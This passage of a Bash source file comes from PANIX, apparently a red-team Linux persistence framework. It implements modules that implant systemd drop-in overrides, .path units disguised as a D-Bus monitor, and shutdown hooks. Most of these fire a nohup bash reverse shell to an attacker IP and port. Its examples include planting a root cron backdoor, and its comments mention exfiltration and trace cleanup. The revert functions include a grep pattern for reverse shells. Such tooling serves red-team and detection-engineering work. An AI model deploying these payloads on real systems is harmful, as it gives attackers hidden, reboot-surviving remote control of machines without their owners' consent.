                if grep -Eq "(bash -i >& /dev/tcp|ExecStart=.*bash -c)" "$service_file"; then
                    service_name=$(basename "$service_file")
                    echo "[+] Found suspicious user-level service for user '$user_name': '$service_name'"

                    # Disable and stop the service
                    su - "$user_name" -c "systemctl --user stop '$service_name'" 2>/dev/null
                    su - "$user_name" -c "systemctl --user disable '$service_name'" 2>/dev/null

                    # Remove the service file
                    rm -f "$service_file"

                    echo "[+] Removed suspicious user-level service for user '$user_name': '$service_name'"
                fi
            done
        fi
    done

    # Reload daemons again
    systemctl daemon-reload

    for user_home in /home/*; do
        if [ -d "$user_home/.config/systemd/user" ]; then
            user_name=$(basename "$user_home")
            su - "$user_name" -c "systemctl --user daemon-reload" 2>/dev/null
        fi
    done

    return 0
}

# Module: setup_systemd_dropin.sh
setup_systemd_dropin() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_service=""

	# Systemd .conf drop-in override persistence.
	#
	# Abuses systemd's override mechanism to inject an ExecStartPost=
	# directive into an existing service. The payload fires every time
	# the service (re)starts — including at boot — without modifying
	# the original unit file.
	#
	# Root path:  /etc/systemd/system/<service>.service.d/override.conf
	# User path:  ~/.config/systemd/user/<service>.service.d/override.conf
	#
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd-system.conf.html

	usage_systemd_dropin() {
		echo "Usage: ./panix.sh --systemd-dropin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --service <name>                   Target service to parasitize (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --service <name>                   Target service to parasitize (required for --custom)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--service )
				shift
				target_service="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — parasitizes a system service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as root — target specific service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337 --service cron"
				echo ""
				echo "--default (as user — parasitizes a user service):"
				echo "./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd-dropin --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &' --service ssh"
				exit 0
				;;
			--help|-h )
				usage_systemd_dropin
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-dropin: $1"
				echo "Try './panix.sh --systemd-dropin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		if [[ -z $target_service ]]; then
			echo "Error: --service must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Auto-detect a suitable target service
	# ================================================================
	# Pick a commonly-running service to parasitize. The payload runs
	# via ExecStartPost= so the real service functions normally.
	#
	# Requirements for a good target:
	#   1. The service must be ENABLED (starts at boot / login)
	#   2. The service must NOT be socket-activated — on Ubuntu 24.04+,
	#      ssh uses ssh.socket, meaning ssh.service never starts on its
	#      own at boot. A drop-in on ssh.service would only fire on
	#      manual restart, not on reboot.
	#   3. The service should be present across most distributions.

	# Helper: check if a service is socket-activated (has a matching .socket unit)
	is_socket_activated() {
		local svc="$1"
		systemctl cat "${svc}.socket" &>/dev/null && \
			systemctl is-enabled "${svc}.socket" &>/dev/null
	}

	if [[ -z "$target_service" ]]; then
		if check_root; then
			# System services — ordered by reliability for boot persistence.
			# ssh/sshd are deprioritized because modern distros use socket
			# activation (ssh.socket) which bypasses ssh.service at boot.
			local candidates=(
				"cron"
				"crond"
				"rsyslog"
				"NetworkManager"
				"systemd-logind"
				"systemd-journald"
				"dbus"
				"polkit"
				"ssh"
				"sshd"
			)

			for candidate in "${candidates[@]}"; do
				# Must be enabled (starts at boot)
				if ! systemctl is-enabled "${candidate}.service" &>/dev/null; then
					continue
				fi
				# Skip socket-activated services — the .service unit
				# won't start on its own at boot
				if is_socket_activated "$candidate"; then
					echo "[*] Skipping ${candidate}.service (socket-activated, won't start at boot)."
					continue
				fi
				# Verify it's actually running
				if systemctl is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		else
			# User services — pick from common user session services.
			# These start when the user session begins (graphical login).
			local candidates=(
				"pipewire"
				"pulseaudio"
				"dbus"
				"gpg-agent"
				"at-spi-dbus-bus"
			)

			for candidate in "${candidates[@]}"; do
				if systemctl --user is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		fi

		if [[ -z "$target_service" ]]; then
			echo "[-] Error: Could not auto-detect a suitable running service."
			echo "    Specify a target with --service <name>."
			exit 1
		fi

		echo "[*] Auto-detected target service: ${target_service}.service"
	else
		# Validate user-specified service exists
		if check_root; then
			if ! systemctl cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known system service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
			# Warn about socket-activated services
			if is_socket_activated "$target_service"; then
				echo "[!] Warning: '${target_service}.service' appears to be socket-activated."
				echo "[!] The drop-in may NOT fire on boot (only on manual restart)."
				echo "[!] Consider using a non-socket-activated service like 'cron' instead."
			fi
		else
			if ! systemctl --user cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known user service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
		fi
		echo "[*] Target service: ${target_service}.service"
	fi

	# ================================================================
	# Deploy the drop-in override
	# ================================================================
	# We use a wrapper script instead of inlining the payload in
	# ExecStartPost=. This avoids:
	#   1. Nested quoting issues (systemd's exec parser breaks on
	#      single quotes inside single-quoted /bin/sh -c '...' args)
	#   2. Boot timing — the wrapper includes a small delay so the
	#      network is up before the reverse shell connects.
	#
	# The drop-in override .conf points ExecStartPost= at the wrapper.

	local dropin_dir=""
	local dropin_conf=""
	local wrapper_script=""

	if check_root; then
		dropin_dir="/etc/systemd/system/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="/usr/local/lib/.panix-dropin.sh"
	else
		dropin_dir="${HOME}/.config/systemd/user/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="${HOME}/.local/lib/.panix-dropin.sh"
	fi

	mkdir -p "$dropin_dir"
	mkdir -p "$(dirname "$wrapper_script")"

	# Create the wrapper script.
	# The sleep gives the network stack time to initialise on boot.
	printf '#!/bin/sh\n# PANIX\nsleep 10\n%s\n' "$payload" > "$wrapper_script"
	chmod 0755 "$wrapper_script"
	echo "[+] Created wrapper script: $wrapper_script"

	# Write the drop-in override
	printf '# PANIX\n[Service]\nExecStartPost=%s\n' "$wrapper_script" > "$dropin_conf"

	if [[ ! -f "$dropin_conf" ]]; then
		echo "[-] Error: Failed to create drop-in override at $dropin_conf."
		exit 1
	fi

	chmod 0644 "$dropin_conf"
	echo "[+] Created drop-in override: $dropin_conf"

	# Fix ownership when running as root for non-root users' user services
	if check_root && [[ "$dropin_dir" == /home/* ]]; then
		local home_dir
		home_dir=$(echo "$dropin_dir" | grep -oP '^/home/[^/]+')
		local owner
		owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
		if [[ -n "$owner" ]]; then
			chown -R "$owner" "${home_dir}/.config/systemd"
			chown "$owner" "$wrapper_script"
			chown "$owner" "$(dirname "$wrapper_script")"
		fi
	fi

	# Reload the daemon so systemd picks up the new drop-in
	if check_root; then
		systemctl daemon-reload
		echo "[+] Reloaded systemd daemon."
	else
		systemctl --user daemon-reload
		echo "[+] Reloaded user systemd daemon."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Systemd drop-in persistence established!"
	echo "[*] Drop-in:  $dropin_conf"
	echo "[*] Wrapper:  $wrapper_script"
	echo "[*] Payload fires via ExecStartPost= every time ${target_service}.service starts."
	if check_root; then
		echo "[*] To trigger immediately: sudo systemctl restart ${target_service}.service"
	else
		echo "[*] To trigger immediately: systemctl --user restart ${target_service}.service"
	fi
	echo "[*] Persistence survives reboots — the drop-in loads automatically."
}

# Revert Module: revert_systemd_dropin.sh
revert_systemd_dropin() {
	usage_revert_systemd_dropin() {
		echo "Usage: ./panix.sh --revert systemd-dropin"
		echo "Reverts any changes made by the setup_systemd_dropin module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove PANIX drop-in overrides from system services
	# ================================================================
	# System drop-ins live in /etc/systemd/system/<service>.service.d/
	# We look for .conf files containing "# PANIX".

	if check_root; then
		local system_dropin_base="/etc/systemd/system"
		local system_daemon_reload=0

		for dropin_dir in "${system_dropin_base}"/*.service.d; do
			if [[ -d "$dropin_dir" ]]; then
				for conf_file in "${dropin_dir}"/*.conf; do
					if [[ -f "$conf_file" ]] && grep -q "# PANIX" "$conf_file" 2>/dev/null; then
						rm -f "$conf_file"
						echo "[+] Removed drop-in override: $conf_file"
						found=1
						system_daemon_reload=1

						# Remove the .service.d directory if now empty
						if [[ -z "$(ls -A "$dropin_dir" 2>/dev/null)" ]]; then
							rmdir "$dropin_dir" 2>/dev/null
							echo "[+] Removed empty drop-in directory: $dropin_dir"
						fi
					fi
				done
			fi
		done

		# Remove system-level wrapper script
		local system_wrapper="/usr/local/lib/.panix-dropin.sh"
		if [[ -f "$system_wrapper" ]] && grep -q "# PANIX" "$system_wrapper" 2>/dev/null; then
			rm -f "$system_wrapper"
			echo "[+] Removed wrapper script: $system_wrapper"
			found=1
		fi

		if [[ $system_daemon_reload -eq 1 ]]; then
			systemctl daemon-reload
			echo "[+] Reloaded systemd daemon."
		fi
	fi

	# ================================================================
	# Step 2: Remove PANIX drop-in overrides from user services
	# ================================================================
	# User drop-ins live in ~/.config/systemd/user/<service>.service.d/

	revert_user_dropins() {
		local home_dir="$1"
		local user_dropin_base="${home_dir}/.config/systemd/user"
		local user_daemon_reload=0

		if [[ ! -d "$user_dropin_base" ]]; then
			# Still check for orphaned wrapper script
			local user_wrapper="${home_dir}/.local/lib/.panix-dropin.sh"
			if [[ -f "$user_wrapper" ]] && grep -q "# PANIX" "$user_wrapper" 2>/dev/null; then
				rm -f "$user_wrapper"
				echo "[+] Removed wrapper script: $user_wrapper"
				found=1
			fi
			return
		fi

		for dropin_dir in "${user_dropin_base}"/*.service.d; do
			if [[ -d "$dropin_dir" ]]; then
				for conf_file in "${dropin_dir}"/*.conf; do
					if [[ -f "$conf_file" ]] && grep -q "# PANIX" "$conf_file" 2>/dev/null; then
						rm -f "$conf_file"
						echo "[+] Removed drop-in override: $conf_file"
						found=1
						user_daemon_reload=1

						# Remove the .service.d directory if now empty
						if [[ -z "$(ls -A "$dropin_dir" 2>/dev/null)" ]]; then
							rmdir "$dropin_dir" 2>/dev/null
							echo "[+] Removed empty drop-in directory: $dropin_dir"
						fi
					fi
				done
			fi
		done

		# Remove user-level wrapper script
		local user_wrapper="${home_dir}/.local/lib/.panix-dropin.sh"
		if [[ -f "$user_wrapper" ]] && grep -q "# PANIX" "$user_wrapper" 2>/dev/null; then
			rm -f "$user_wrapper"
			echo "[+] Removed wrapper script: $user_wrapper"
			found=1
		fi

		if [[ $user_daemon_reload -eq 1 ]]; then
			# Try to reload the user daemon
			local username
			username=$(basename "$home_dir")
			if check_root; then
				# When running as root, use su to reload the user daemon
				su - "$username" -c "systemctl --user daemon-reload" 2>/dev/null
			else
				systemctl --user daemon-reload 2>/dev/null
			fi
			echo "[+] Reloaded user systemd daemon for: $home_dir"
		fi
	}

	if check_root; then
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_user_dropins "$user_home"
			fi
		done
		revert_user_dropins "/root"
	else
		revert_user_dropins "$HOME"
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX systemd drop-in persistence artifacts found."
	else
		echo "[+] Systemd drop-in persistence reverted."
	fi

	return 0
}

# Module: setup_systemd_path.sh
setup_systemd_path() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local watch_path=""

	# systemd .path unit persistence.
	#
	# Abuses systemd's PathModified= / PathChanged= / PathExists=
	# directives to trigger a service whenever a watched file or
	# directory is modified.
	#
	# This is a unique trigger mechanism: inotify-based, event-driven,
	# zero polling. The .path unit watches a filesystem path and
	# activates its companion .service unit on every change.
	#
	# Default watch target: /var/log/auth.log (Debian/Ubuntu) or
	# /var/log/secure (RHEL/CentOS/Fedora) — fires on every SSH login,
	# sudo invocation, su command, passwd change, etc.
	#
	# Root only for system-wide deployment.
	# Non-root can deploy as a systemd user unit.
	#
	# Cross-distro: all systems running systemd (vast majority).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_systemd_path() {
		echo "Usage: ./panix.sh --systemd-path [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --watch <path>                     File/directory to watch (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --watch <path>                     File/directory to watch (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--watch )
				shift
				watch_path="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --systemd-path --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (custom watch path):"
				echo "sudo ./panix.sh --systemd-path --default --ip 10.10.10.10 --port 1337 --watch /var/log/syslog"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd-path --custom --payload '/tmp/backdoor.sh' --watch /tmp"
				exit 0
				;;
			--help|-h )
				usage_systemd_path
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-path: $1"
				echo "Try './panix.sh --systemd-path --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Check systemd is available
	if ! command -v systemctl &>/dev/null; then
		echo "Error: systemctl not found. This module requires systemd."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd-path --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --systemd-path --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local unit_dir=""
	local unit_prefix="dbus-org.freedesktop.path-monitor"

	if check_root; then
		is_root=1
		unit_dir="/usr/local/lib/systemd/system"
	else
		unit_dir="${HOME}/.config/systemd/user"
	fi

	mkdir -p "$unit_dir"

	# ================================================================
	# Step 1: Auto-detect a suitable watch path
	# ================================================================

	if [[ -z "$watch_path" ]]; then
		# Prefer auth log (fires on every authentication event)
		if [[ -f /var/log/auth.log ]]; then
			watch_path="/var/log/auth.log"
		elif [[ -f /var/log/secure ]]; then
			watch_path="/var/log/secure"
		elif [[ -f /var/log/syslog ]]; then
			watch_path="/var/log/syslog"
		elif [[ -d /var/log/journal ]]; then
			# journald-only system — watch the journal directory
			watch_path="/var/log/journal"
		elif [[ -f /var/log/messages ]]; then
			watch_path="/var/log/messages"
		else
			echo "[-] Error: Could not auto-detect a suitable watch path."
			echo "    Specify one with --watch <path>."
			exit 1
		fi

		echo "[*] Auto-detected watch path: $watch_path"
	else
		if [[ ! -e "$watch_path" ]]; then
			echo "[!] Warning: '$watch_path' does not exist yet."
			echo "[!] The .path unit will activate when the path is created."
		fi
		echo "[*] Watch path: $watch_path"
	fi

	# ================================================================
	# Step 2: Create the payload script
	# ================================================================

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.path-monitor"

	if [[ $is_root -eq 0 ]]; then
		payload_dir="${HOME}/.local/lib/.panix"
		payload_script="${payload_dir}/.path-monitor"
	fi

	mkdir -p "$payload_dir"

	# The payload script includes a rate-limit check to avoid
	# firing too rapidly on log files that update frequently.
	# The service unit uses KillMode=process, so backgrounded
	# child processes survive after the script exits.
	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System path monitoring handler

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

LOCKFILE="/tmp/.panix-path-monitor.lock"
COOLDOWN=30

# Rate-limit: skip if triggered within the last COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE"

# Execute payload (KillMode=process in the service unit ensures
# backgrounded children survive after this script exits)
${payload} # PANIX

exit 0
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create the .service unit
	# ================================================================

	local service_file="${unit_dir}/${unit_prefix}.service"

	cat > "$service_file" << SVCEOF
[Unit]
Description=D-Bus Path Monitor Service

[Service]
Type=oneshot
ExecStart=${payload_script}
KillMode=process
SVCEOF

	chmod 0644 "$service_file"
	echo "[+] Created service unit: $service_file"

	# ================================================================
	# Step 4: Create the .path unit
	# ================================================================

	local path_file="${unit_dir}/${unit_prefix}.path"

	# Use PathModified for files (fires on content change)
	# Use PathChanged for directories (fires on dir entry change)
	local path_directive="PathModified"
	if [[ -d "$watch_path" ]]; then
		path_directive="PathChanged"
	fi

	local wanted_by="multi-user.target"
	if [[ $is_root -eq 0 ]]; then
		wanted_by="default.target"
	fi

	cat > "$path_file" << PATHEOF
[Unit]
Description=D-Bus Path Monitor

[Path]
${path_directive}=${watch_path}
Unit=${unit_prefix}.service

[Install]
WantedBy=${wanted_by}
PATHEOF

	chmod 0644 "$path_file"
	echo "[+] Created path unit: $path_file"

	# ================================================================
	# Step 5: Enable and start the path unit
	# ================================================================

	if [[ $is_root -eq 1 ]]; then
		systemctl daemon-reload
		systemctl enable "${unit_prefix}.path" &>/dev/null
		systemctl start "${unit_prefix}.path" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.path (system scope)"
	else
		systemctl --user daemon-reload
		systemctl --user enable "${unit_prefix}.path" &>/dev/null
		systemctl --user start "${unit_prefix}.path" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.path (user scope)"
	fi

	# Validate the path unit is active
	local status_cmd="systemctl"
	if [[ $is_root -eq 0 ]]; then
		status_cmd="systemctl --user"
	fi

	if $status_cmd is-active "${unit_prefix}.path" &>/dev/null; then
		echo "[+] Path unit is active and watching."
	else
		echo "[!] Warning: Path unit may not be active. Check with:"
		echo "    $status_cmd status ${unit_prefix}.path"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd .path unit persistence established!"
	echo "[*] Path unit:      $path_file"
	echo "[*] Service unit:   $service_file"
	echo "[*] Payload script: $payload_script"
	echo "[*] Watch path:     $watch_path"
	echo "[*] Directive:      $path_directive"
	echo ""
	echo "[*] Trigger: any modification to $watch_path"
	if [[ "$watch_path" == "/var/log/auth.log" ]] || [[ "$watch_path" == "/var/log/secure" ]]; then
		echo "[*] This includes: SSH logins, sudo, su, passwd, any PAM activity"
	fi
	echo "[*] Rate-limited to once per 30 seconds to avoid rapid re-triggering."
	echo ""
	echo "[*] Survives reboots (enabled via systemd)."
	echo "[*] To verify: $status_cmd status ${unit_prefix}.path"
	echo "[*] To trigger: modify the watched file (e.g., SSH into the system)"
}

# Revert Module: revert_systemd_path.sh
revert_systemd_path() {
	usage_revert_systemd_path() {
		echo "Usage: ./panix.sh --revert systemd-path"
		echo "Reverts any changes made by the setup_systemd_path module."
	}

	local found=0
	local unit_prefix="dbus-org.freedesktop.path-monitor"

	# ================================================================
	# Step 1: Revert system-wide units (root)
	# ================================================================

	if check_root; then
		local system_dirs=(
			"/usr/local/lib/systemd/system"
			"/etc/systemd/system"
		)

		for unit_dir in "${system_dirs[@]}"; do
			local path_file="${unit_dir}/${unit_prefix}.path"
			local service_file="${unit_dir}/${unit_prefix}.service"

			if [[ -f "$path_file" ]] || [[ -f "$service_file" ]]; then
				# Stop and disable the path unit
				systemctl stop "${unit_prefix}.path" &>/dev/null
				systemctl disable "${unit_prefix}.path" &>/dev/null
				echo "[+] Stopped and disabled ${unit_prefix}.path"

				# Remove unit files
				if [[ -f "$path_file" ]]; then
					rm -f "$path_file"
					echo "[+] Removed path unit: $path_file"
				fi
				if [[ -f "$service_file" ]]; then
					rm -f "$service_file"
					echo "[+] Removed service unit: $service_file"
				fi

				systemctl daemon-reload
				found=1
			fi
		done

		# Remove root payload script
		local payload_script="/usr/local/lib/.panix/.path-monitor"
		if [[ -f "$payload_script" ]]; then
			rm -f "$payload_script"
			echo "[+] Removed payload script: $payload_script"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Revert user-scope units (current user or all users)
	# ================================================================

	local user_homes=()
	if check_root; then
		# Root: clean up all user homes
		for user_home in /home/*; do
			[[ -d "$user_home" ]] && user_homes+=("$user_home")
		done
		# Also check root's own home
		user_homes+=("/root")
	else
		user_homes+=("$HOME")
	fi

	for user_home in "${user_homes[@]}"; do
		local user_unit_dir="${user_home}/.config/systemd/user"
		local path_file="${user_unit_dir}/${unit_prefix}.path"
		local service_file="${user_unit_dir}/${unit_prefix}.service"

		if [[ -f "$path_file" ]] || [[ -f "$service_file" ]]; then
			# Try to stop/disable (may fail if not the running user)
			if [[ "$user_home" == "$HOME" ]] || [[ "$user_home" == "/root" && $EUID -eq 0 ]]; then
				systemctl --user stop "${unit_prefix}.path" &>/dev/null
				systemctl --user disable "${unit_prefix}.path" &>/dev/null
				systemctl --user daemon-reload &>/dev/null
			fi

			if [[ -f "$path_file" ]]; then
				rm -f "$path_file"
				echo "[+] Removed user path unit: $path_file"
			fi
			if [[ -f "$service_file" ]]; then
				rm -f "$service_file"
				echo "[+] Removed user service unit: $service_file"
			fi
			found=1
		fi

		# Remove user payload script
		local user_payload="${user_home}/.local/lib/.panix/.path-monitor"
		if [[ -f "$user_payload" ]]; then
			rm -f "$user_payload"
			echo "[+] Removed user payload script: $user_payload"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfile
	# ================================================================

	if [[ -f /tmp/.panix-path-monitor.lock ]]; then
		rm -f /tmp/.panix-path-monitor.lock
		echo "[+] Removed rate-limit lockfile."
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX systemd .path persistence artifacts found."
	else
		echo "[+] systemd .path unit persistence reverted."
	fi

	return 0
}

# Module: setup_systemd_shutdown.sh
setup_systemd_shutdown() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# systemd-shutdown hook persistence.
	#
	# Drops a script into /usr/lib/systemd/system-shutdown/ (or
	# /lib/systemd/system-shutdown/). systemd executes all scripts in
	# this directory during system shutdown/reboot, receiving one argument:
	# "halt", "poweroff", "reboot", or "kexec".
	#
	# This is useful for:
	#   - Last-chance data exfiltration before shutdown
	#   - Planting persistence artifacts that only exist briefly
	#   - Modifying boot config just before reboot
	#   - Cleanup of forensic traces
	#
	# The payload runs late in the shutdown sequence, after most services
	# have stopped but before filesystems are unmounted.
	#
	# Root only: requires write access to system-shutdown directory
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_systemd_shutdown() {
		echo "Usage: ./panix.sh --systemd-shutdown [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --systemd-shutdown --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom (plant cron job at shutdown for post-reboot persistence):"
				echo "sudo ./panix.sh --systemd-shutdown --custom --payload 'echo \"* * * * * root /tmp/backdoor.sh\" >> /etc/cron.d/panix'"
				exit 0
				;;
			--help|-h )
				usage_systemd_shutdown
				exit 0
				;;
			* )
				echo "Invalid option for --shutdown: $1"
				echo "Try './panix.sh --systemd-shutdown --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --systemd --shutdown requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-shutdown --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Find system-shutdown directory
	local shutdown_dir=""
	for candidate in /usr/lib/systemd/system-shutdown /lib/systemd/system-shutdown; do
		if [[ -d "$candidate" ]]; then
			shutdown_dir="$candidate"
			break
		fi
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if [[ -z "$shutdown_dir" ]]; then
		# Create it if systemd is present
		if [[ -d /usr/lib/systemd ]]; then
			shutdown_dir="/usr/lib/systemd/system-shutdown"
		elif [[ -d /lib/systemd ]]; then
			shutdown_dir="/lib/systemd/system-shutdown"
		else
			echo "[-] systemd not found. Cannot install shutdown hook."
			exit 1
		fi
		mkdir -p "$shutdown_dir"
		echo "[*] Created: $shutdown_dir"
	fi

	echo "[*] Using shutdown directory: $shutdown_dir"

	# Create shutdown hook script
	local hook_script="${shutdown_dir}/panix-shutdown.sh"

	if [[ $default -eq 1 ]]; then
		cat > "$hook_script" << HOOK_EOF
#!/bin/bash
# PANIX systemd shutdown hook
# Receives argument: halt|poweroff|reboot|kexec

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Fire reverse shell (best-effort, network may be going down)
nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &

# Give the connection a moment to establish
sleep 2

exit 0
HOOK_EOF
	else
		cat > "$hook_script" << HOOK_EOF
#!/bin/bash
# PANIX systemd shutdown hook
# Receives argument: halt|poweroff|reboot|kexec

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}

exit 0
HOOK_EOF
	fi

	chmod 0755 "$hook_script"
	chown root:root "$hook_script"
	echo "[+] Created shutdown hook: $hook_script"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd-shutdown hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
		echo ""
		echo "[!] NOTE: Network may be partially down during shutdown."
		echo "[!] Reverse shell is best-effort. For reliable shutdown persistence,"
		echo "[!] use --custom to plant artifacts (e.g., cron jobs, profile hooks)"
		echo "[!] that activate after the next boot."
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: System shutdown/reboot/halt."
	echo "[*] The hook runs LATE in the shutdown sequence."
	echo "[*] Survives reboots: yes (the hook script persists)."
	echo ""
	echo "[*] To test: sudo reboot (with listener ready)"
}

